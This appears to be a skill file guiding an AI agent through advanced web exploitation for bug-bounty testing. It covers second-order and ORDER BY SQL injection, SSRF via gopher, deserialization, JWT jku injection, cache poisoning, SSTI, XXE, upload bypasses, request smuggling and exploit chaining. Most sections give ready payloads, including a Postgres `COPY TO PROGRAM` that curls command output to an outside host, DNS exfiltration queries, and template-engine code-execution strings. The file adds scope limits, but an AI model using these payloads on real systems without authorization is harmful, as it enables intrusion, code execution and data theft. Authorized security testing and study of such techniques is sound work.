---
name: advanced_techniques
description: "Multi-condition exploitation — chaining two bugs, cache states, parser differentials, padding oracles, upload handler tricks, service-worker and template-engine edge cases"
---

# Advanced Exploitation — Complex Techniques

> The techniques here require conditions most hackers never assemble: two bugs
> at once, a specific cache state, a parser that must disagree in a precise way,
> or an oracle that takes thousands of requests. They are the difference between
> a competent scanner and an expert.

## First test for each

| Idea | Cheapest first request |
|---|---|
| Second-order SQLi | save `zz'7731` in a field other jobs read; look for errors or truncation in exports and reports |
| `ORDER BY` injection | `sort=(CASE WHEN 1=1 THEN id ELSE name END)` vs `1=2`: order changes |
| SSRF gopher / schemes | send `gopher://<oob>:80/_x` and `dict://<oob>/x` to the fetcher: which schemes arrive? |
| Phar | a path parameter given `phar:///nonexistent`: an error naming phar (and PHP < 8) |
| `jku`/`x5u` | your OOB URL in the header of your own token: does a fetch arrive? |
| Race | two identical requests in one HTTP/2 burst on your own coupon or invite: two successes? |
| Cache key | `?cb=<random>` plus one odd encoding of the path: does a clean request hit that entry? |
| SSTI | `${{<%[%'"}}%\` in the field: an error naming the engine |

## SQLi — advanced

### Second-order with a trusted writer

Payload stored by a *different* actor than the one who triggers it:

```
1. Support agent saves your ticket title:  x', (SELECT version())-- -
2. Nightly job concatenates titles into an internal report query
3. Report errors → data in the error, visible only via your follow-up ticket
```

Requires patience and an oracle you do not control. Prove by storing, triggering,
and reading back through the legitimate UI.

### Stacked-query RCE on Postgres via COPY

```sql
; COPY (SELECT '') TO PROGRAM 'curl http://collab/$(id | base64)' --
```

Needs superuser. Check with `SELECT current_user, usesuper FROM pg_user WHERE usename=current_user`
(that check alone proves the RCE path; run `COPY ... TO PROGRAM` only with
program permission, and only an `nslookup <id>.oast.fun`-style marker).
If `usesuper` is false, check `pg_read_server_files` / `pg_execute_server_program` role membership.

### DNS exfiltration with length limits

Data leaves in DNS labels — 63 chars per label, case-insensitive:

```sql
-- chunk the secret across labels
SELECT LOAD_FILE(CONCAT('\\\\', HEX(SUBSTRING(@@version,1,30)), '.',
  HEX(SUBSTRING(current_user(),1,30)), '.<id>.oast.fun\\a'))   -- MySQL on Windows
```

Design the query so a lost packet does not corrupt the reconstruction — label
positions encode offsets.

### The `ORDER BY` injection nobody tests

`ORDER BY` cannot be parameterized, so it is concatenated — and it accepts
subqueries in most engines:

```
?sort=(CASE WHEN (SELECT SUBSTRING(version(),1,1))='8' THEN id ELSE name END)
```

Full blind extraction through a parameter the scanner never flags as injectable
— prove it with metadata (`version()`, `current_user`), not table contents.

## XSS — advanced

### Service-worker persistence

A worker registered through XSS rewrites later pages in its scope after the XSS
is gone. It needs a same-origin script URL served with a JavaScript MIME type
(upload, JSONP, reflected JS; not `blob:` or `data:`); its scope is that file's
directory unless the response sends `Service-Worker-Allowed`. On a bounty
target, show only that `navigator.serviceWorker.register` resolves on your own
account, then unregister.

### CSRF + XSS chain into ATO without any reflection

1. CSRF forces the victim to save a payload into their *own* profile (self-XSS
   by construction)
2. The payload is rendered when a *support agent* views the ticket — your
   self-XSS is now stored XSS in an admin context
3. Prove it with a blind-XSS callback carrying only the admin page URL and
   title (`xss` §Blind XSS); never collect a staff session token

The trick is routing self-XSS through another user's rendering surface.

### DOM clobbering to defeat filters

When the app reads a global it never declared (`window.config?.src`), surviving
markup can supply it:

```html
<a id="config"></a><a id="config" name="src" href="https://attacker/x.js"></a>
```

`config.src` is now the second anchor, which stringifies to its `href`. It does
nothing if the script defines `config` itself.

### Cache-based XSS without any reflection

Poison the cache key via an unkeyed header whose value lands in a *script* src:

```
X-Forwarded-Host: evil.tld
→ page renders <script src="//evil.tld/analytics.js">
→ cached for every visitor
```

Combine with `cache_poisoning` key-learning; this is poisoning where the
payload is a script include, not text. Test only under your own cache-buster key.

## SSRF — advanced

### Gopher for full request smuggling to internal services

```
gopher://127.0.0.1:6379/_INFO%20server%0d%0aQUIT%0d%0a
```

If the SSRF allows arbitrary schemes, gopher speaks raw TCP to Redis, SMTP,
memcached, FastCGI — any line-oriented protocol. Prove it with a read-only
command whose reply comes back (`INFO server` → `redis_version:`); writing
keys, `flushall`, cron or `authorized_keys` writes change the target and are
the escalation to describe, not run. Gopher is the single highest-impact SSRF
escalation and is usually forgotten.

### DNS rebinding past allowlists

One name, TTL 0, a different answer on each lookup: first a public IP (passes
the check), then `169.254.169.254` (used by the fetch). Requires a rebinding service you
control and a validator that resolves then fetches separately.

### Partial-response oracle

Internal services leak state in connection behavior even when the body is
dropped: connection accepted vs refused, TLS handshake vs plain reset, timing on
slow endpoints. Map the internal network with connection-level signals alone.

## Deserialization — advanced

### Gadget chains through multiple libraries

Real targets have several libraries; chains can traverse them:

```
CommonsBeanutils (entry) → TemplatesImpl (payload) → Javassist (loader)
```

`ysoserial` prints the required libraries per gadget — read that list against
the jars in the app's `WEB-INF/lib` (visible via LFI or an error page).

### Shiro key brute-force via remembered-AES padding

Shiro encrypts the rememberMe cookie with a *static* key from `shiro.ini`.
Public key lists (~100 common keys) are brute-forceable offline: a valid key
decrypts without a `BadPaddingException`, detectable by the *absence* of
`deleteMe` in the response.

### PHP phar deserialization without unserialize

PHP below 8.0 only (8.0 stopped unserializing phar metadata on file access):
`file_exists('phar://...')` triggers `__destruct` on embedded metadata, so any
filesystem function taking a user path is a deserialization sink:

```php
// phar.phar with metadata = gadget chain
file_exists("phar://evil.phar/test.txt");
```

Check every path parameter, not just `unserialize()` calls.

## Auth — advanced

### JWT via jku/x5u injection

```json
{"alg":"RS256","jku":"https://attacker/jwks.json","kid":"1"}
```

The server fetches *your* JWKS to verify. Host a JWKS with a key you control
(needs a public server — the sandbox has none; an interactsh hit on the `jku`
URL already proves the fetch, see `authentication_jwt`).
Same for `x5u` and `x5c`. Blocked? Try `kid` path traversal:
`alg: HS256` with `kid: "../../dev/null"`, signed with an empty secret.

### OAuth mix-up and pre-account-takeover

Two OAuth providers, one client: the code from provider A redeemed against
provider B's token endpoint with the same `redirect_uri`. Pre-account takeover:
register with a victim's email via one flow, then trigger verification through
another whose email you control.

### Subdomain takeover into cookie tossing

Take over `dev.target.com` (see the takeover skill), then set cookies for
`target.com` from it:

```
Set-Cookie: session=attacker; Domain=target.com
```

Cookie tossing onto a parent domain can fixate the victim's session. Requires
the parent app to read cookies without `__Host-` prefixing.

## Race — advanced

### Single-packet attack (HTTP/2)

All N requests in one TCP packet — no thread timing jitter:

```
h2: 20 concurrent POST /coupon/apply streams, one frame burst
```

It narrows the window far more than threads do. Turbo Intruder is not in the
sandbox: use the `httpx` HTTP/2 burst in `race_conditions`, or build the
single-packet send with the `h2` library (headers for every stream first,
then all final DATA frames in one `sendall`).

### Multi-endpoint races

The invariant spans two endpoints: apply coupon (`/coupon`) and checkout
(`/checkout`) must race *together*, not each against itself. Send half the
bursts to each.

### Last-byte sync

HTTP/1.1: on N connections send each request minus its final byte, wait, then
send all the final bytes together.

## Cache — advanced

### Key normalization collision

```
/profile?user=alice  and  /profile%3fuser=alice  → same cache key?
```

Find two *different* requests that normalize to one key: encoded delimiters,
dot-segments, trailing slashes. Store alice's page under the key bob will
request.

### Header-based poisoning of webhooks

Webhooks are URLs — poison the config endpoint that renders them, then receive
the victim's event data at your host.

## SSTI — advanced

### Engine identification before payloads

`{{7*'7'}}` → `49` (Twig) vs `7777777` (Jinja2); `${7*7}` (Freemarker/Velocity/
Spring EL/Mako); `#{7*7}` (Ruby ERB-ish/Thymeleaf inline); `<%= 7*7 %>` (ERB/EJS);
`{{=7*7}}` (doT); `@(7*7)` (Razor). Error messages name the engine — trigger one
with `{{`/`${`.

### Code execution per engine

These work on **unsandboxed** engines. A real sandbox blocks them; then look for
an escape CVE for the exact version (Jinja2 below 3.1.6 has several, e.g.
CVE-2025-27516).

| Engine | Payload |
|---|---|
| Jinja2 | `{{ lipsum.__globals__['os'].popen('id').read() }}`, `{{ cycler.__init__.__globals__.os.popen('id').read() }}`; `_` filtered: `{{ request|attr('\x5f\x5fclass\x5f\x5f') }}` / `request.args` smuggling |
| Twig | `{{ ['id']|filter('system') }}`, `{{ ['id']|map('passthru') }}`; Twig 1: `{{ _self.env.registerUndefinedFilterCallback('exec') }}{{ _self.env.getFilter('id') }}` |
| Freemarker | `<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}` (blocked by a restrictive `new_builtin_class_resolver`) |
| Velocity | `#set($e="")$e.getClass().forName("java.lang.Runtime").getRuntime().exec("id")` |
| Thymeleaf (Spring) | `__${T(java.lang.Runtime).getRuntime().exec('id')}__::.x` in view names / fragment expressions (pre-processing) |
| Handlebars (Node) | prototype access via `constructor` gadget (patched in ≥ 4.6 unless `allowProtoPropertiesByDefault`) |
| Pug / EJS options | `settings[view options]` injection (see `express`) |

Blind SSTI: time (`{{ cycler.__init__.__globals__.os.popen('sleep 5').read() }}`)
or OOB (`blind_oob_exploitation`).

## XXE — advanced

- **Error-based via local DTD** (no egress): reuse a DTD on the server that defines a parameter entity you can redefine — e.g. `/usr/share/yelp/dtd/docbookx.dtd` (`ISOamso`), `/usr/share/xml/fontconfig/fonts.dtd` (`expr`), Windows `C:\Windows\System32\wbem\xml\cim20.dtd` (`SuperClass`) — and make the file content appear in a parser error message.
- **XInclude** when you control a value, not the document: `<x xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/hostname"/></x>`.
- **Containers**: SVG uploads, DOCX/XLSX/PPTX (`[Content_Types].xml`, `word/document.xml`), SAML (`saml`), SOAP, RSS/Atom imports, GPX/KML, PDF XFA, `application/xml` accepted by JSON endpoints (switch the content type).
- **Java**: `jar:` protocol for file upload + extraction tricks; `netdoc:`; FTP OOB for multi-line exfiltration.
- **PHP**: `php://filter/convert.base64-encode/resource=` to read source with special characters.

## File upload — advanced

| Technique | Use |
|---|---|
| Polyglots (GIF89a + PHP, JPEG with PHP in EXIF comment, PDF/JS) | pass content sniffing and still execute/render |
| Extension tricks | `.php5 .phtml .phar .pht .phps`, `shell.php.jpg` with misconfigured `AddHandler`, `shell.php%00.jpg` (old), `shell.php.` / `shell.php::$DATA` (Windows), `.htaccess` upload (`AddType application/x-httpd-php .jpg`), `web.config` upload on IIS |
| Content-Type / magic mismatch | server checks only one of them |
| Filename injection | path traversal in `filename="../../x"`, null bytes, overlong names, XSS/SQLi in filenames shown elsewhere |
| Archives | zip slip (`../` entries) on extraction, symlink entries pointing at server files (read back via the app), zip bombs (don't) |
| Image processing | ImageMagick (`MVG`/`MSL` delegates, ImageTragick-class, CVE-2022-44268 PNG text chunk file read), Ghostscript via EPS/PDF, ExifTool CVE-2021-22204 (DjVu), libvips/ffmpeg (HLS playlist SSRF/file read `concat:`) |
| Race | file served before AV/validation deletes it — request it in a tight loop while uploading |
| Storage | uploads to S3/GCS with client-controlled key/`Content-Type` → stored XSS on the bucket domain or overwriting others' files |

## Request smuggling — turning desync into impact

1. Confirm desync with a timing or differential response (`http_request_smuggling`).
2. **Capture**: smuggle a request whose body parameter (e.g. a comment field) absorbs the next request line and headers, and send your *second account's* request right after → its cookie appears in the stored comment.
3. **Poison**: make the next response on the connection a redirect to your host (with Host-header-based redirects) — demonstrate on your own follow-up request only.
4. **Bypass front-end rules**: smuggle `GET /admin` with internal headers the front end would strip.
Always use your own second session as the "victim" and keep it to a few attempts; desync affects real users.

## GraphQL — advanced

- **Batching / aliasing** to defeat rate limits: 100 aliases of `login`/`verifyOtp` in one request.
- **Field suggestions** (`Did you mean ...?`) rebuild the schema with introspection off (Clairvoyance).
- **Persisted queries / APQ**: send arbitrary queries with `extensions.persistedQuery` hashes the server accepts.
- **Mutations without object-level checks** reached through nested resolvers (`user { organization { members { email } } }`).
- **Directive abuse**: `@include`/`@skip` overloading, custom directives (`@auth` applied inconsistently).
- **CSRF**: GET queries or `application/x-www-form-urlencoded`/`text/plain` accepted for mutations.

## Access control — advanced

- **Method/verb confusion**: `HEAD` passing through GET-only auth, `X-HTTP-Method-Override`.
- **Path normalization** (`proxy_path_confusion`).
- **Multi-step flows**: authorization checked on step 1, not on step 3's direct request.
- **Tenant headers**: `X-Tenant-ID`, `X-Org`, subdomain-based tenant + API host ignoring it.
- **Stale permissions**: removed member's API keys/sessions/invites still valid; downgraded role keeps cached JWT claims until expiry.
- **Exports/reports/webhooks**: async jobs executed with elevated service identity over user-supplied filters.

## Combining — the expert's habit

The techniques above compose:

```
LFI → phar deserialization → file write → webshell → read config → internal SSRF → metadata → RCE
```

A chain needs each link *executed* and *evidenced* — and on a bounty target
each link stops at its own proof (a marker file, not a webshell; a role name,
not metadata credentials). Use `post_exploitation` for reach rules and
`exploit_chaining` for candidate links — but the composition itself is where
expert judgment lives: which link is cheapest to try first,
which failure is silent, which is loud.

## Anti-patterns

- Running a 5,000-request blind extraction before a 2-request boolean check
- Dropping payloads that only work on engines the target does not run
- Assuming WAF = no injection (encoding ladders exist for a reason)
- Reporting a chain you did not execute end-to-end
- Leaving a desynced connection or poisoned cache entry behind
